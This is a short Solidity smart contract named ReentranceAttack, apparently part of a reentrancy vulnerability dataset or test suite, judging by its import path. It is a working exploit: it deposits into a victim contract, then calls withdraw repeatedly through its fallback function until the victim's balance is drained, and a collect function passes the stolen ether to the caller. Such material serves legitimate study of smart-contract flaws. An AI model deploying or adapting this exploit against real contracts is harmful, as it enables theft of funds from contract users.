pragma solidity ^0.4.24;
import "../dataset/reentrancy/reentrance.sol";

contract ReentranceAttack {
  Reentrance public victim;
  uint public amount;

  constructor(address _victim) public {
    victim = Reentrance(_victim);
  }

  function attack() public payable {
    amount = msg.value;
    victim.donate.value(msg.value)(address(this));
    victim.withdraw(amount);
  }

  function() public payable {
    if (address(victim).balance >= amount) {
      victim.withdraw(amount);
    }
  }

  function collect() public {
    msg.sender.transfer(address(this).balance);
  }
}
